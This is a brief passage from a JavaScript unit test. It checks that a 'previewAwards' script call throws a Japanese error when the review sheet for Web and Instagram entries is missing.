    expect(() => script.call("previewAwards")).toThrow("「審査用（Web＋Instagram）」のシートがありません");
  });
});
